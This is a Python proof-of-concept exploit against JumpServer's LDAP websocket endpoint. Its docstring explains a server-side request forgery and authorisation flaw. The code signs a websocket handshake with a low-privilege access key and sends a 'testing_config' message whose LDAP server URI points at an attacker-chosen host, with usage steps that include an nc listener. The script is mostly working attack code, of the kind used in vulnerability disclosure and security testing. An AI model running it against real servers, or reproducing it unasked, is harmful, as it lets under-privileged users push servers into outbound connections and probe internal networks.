#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — LdapWebsocket SSRF: a low-privilege user holding only `settings.view_setting`
forces the server to open an arbitrary outbound TCP/LDAP connection to an attacker-chosen
host:port via the /ws/ldap/ "testing_config" message.

CWE-918 (Server-Side Request Forgery) + CWE-863 (Incorrect Authorization — under-privileged gate).

Dynamically verified on official jumpserver/jms_all:v4.10.16: a non-superuser holding only
settings.view_setting opened /ws/ldap/, sent testing_config with
AUTH_LDAP_SERVER_URI=ldap://<listener>, and the server emitted a genuine LDAP root-DSE
search to the attacker's listener. The equivalent HTTP settings API returns 403 for the
same user (negative control).

ROOT CAUSE
apps/settings/ws.py LdapWebsocket.connect() checks only settings.view_setting (a read-only
perm), far below the settings.change_auth required to edit LDAP config via HTTP. receive()
-> run_testing_config -> LDAPTestUtil(config).test_config() -> _test_server_uri() does
Server(server_uri)+Connection(server).open() — a real TCP connect to the attacker-supplied
AUTH_LDAP_SERVER_URI (host+port+scheme fully controlled).

REPRODUCTION GOTCHA
The WS handshake is authenticated by WsSignatureAuthMiddleware using an AccessKey; the
server verifies the signature over request.get_full_path(), so the (request-target) MUST
include the query string, i.e. sign `get /ws/ldap/?category=ldap`.

DEPENDENCY:  pip install websocket-client

USAGE:
    # 1) start a listener the JumpServer server can reach:  nc -lvnp 9999  (or python)
    # 2)
    python3 poc_08_ldap_websocket_ssrf.py ws://<target>/ws/ldap/?category=ldap \
        --key <viewsetting_access_key_id> --secret <viewsetting_access_key_secret> \
        --ldap-uri ldap://<attacker_listener_host>:9999
"""
import argparse
import base64
import datetime
import hashlib
import hmac
import json

import websocket  # pip install websocket-client


def sign_headers(method, path, key_id, secret):
    """Build the HTTP Signature headers JumpServer's WsSignatureAuthMiddleware expects,
    signing '(request-target)', 'accept', 'date' with hmac-sha256. request-target uses the
    FULL path (including ?query)."""
    date = datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")
    accept = "application/json"
    signing_string = (
        "(request-target): %s %s\n" % (method.lower(), path) +
        "accept: %s\n" % accept +
        "date: %s" % date
    )
    sig = base64.b64encode(hmac.new(secret.encode(), signing_string.encode(),
                                    hashlib.sha256).digest()).decode()
    authz = ('Signature keyId="%s",algorithm="hmac-sha256",'
             'headers="(request-target) accept date",signature="%s"' % (key_id, sig))
    return {"Authorization": authz, "Accept": accept, "Date": date}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("ws_url", help="ws://<target>/ws/ldap/?category=ldap")
    ap.add_argument("--key", required=True)
    ap.add_argument("--secret", required=True)
    ap.add_argument("--ldap-uri", required=True, help="ldap://<attacker_listener>:port")
    args = ap.parse_args()

    # derive the request path (with query) for signing
    from urllib.parse import urlparse
    u = urlparse(args.ws_url)
    path = u.path + (("?" + u.query) if u.query else "")
    hdrs = sign_headers("get", path, args.key, args.secret)
    header_list = ["%s: %s" % (k, v) for k, v in hdrs.items()]

    print("[*] connecting WS %s (signed request-target: get %s)" % (args.ws_url, path))
    ws = websocket.create_connection(args.ws_url, header=header_list, timeout=15)
    print("[+] WS CONNECTED (handshake accepted) -> low-priv user passed connect() gate "
          "(only settings.view_setting checked)")

    msg = {
        "msg_type": "testing_config",
        "AUTH_LDAP_SERVER_URI": args.ldap_uri,     # attacker-controlled host:port:scheme -> SSRF
        "AUTH_LDAP_BIND_DN": "cn=admin,dc=x",
        "AUTH_LDAP_BIND_PASSWORD": "x",
        "AUTH_LDAP_SEARCH_OU": "dc=x",
        "AUTH_LDAP_SEARCH_FILTER": "(uid=%(user)s)",
        "AUTH_LDAP_USER_ATTR_MAP": {"username": "uid", "name": "cn", "email": "mail"},
        "AUTH_LDAP_START_TLS": False,
        "AUTH_LDAP": True,
    }
    ws.send(json.dumps(msg))
    print("[*] sent testing_config AUTH_LDAP_SERVER_URI=%s" % args.ldap_uri)
    try:
        resp = ws.recv()
        print("[*] server response: %s" % resp[:300])
    except Exception as e:
        print("[*] recv: %s" % e)
    ws.close()
    print("[+] SSRF: check your listener — the JumpServer server should have connected to %s "
          "and emitted an LDAP root-DSE search." % args.ldap_uri)


if __name__ == "__main__":
    main()
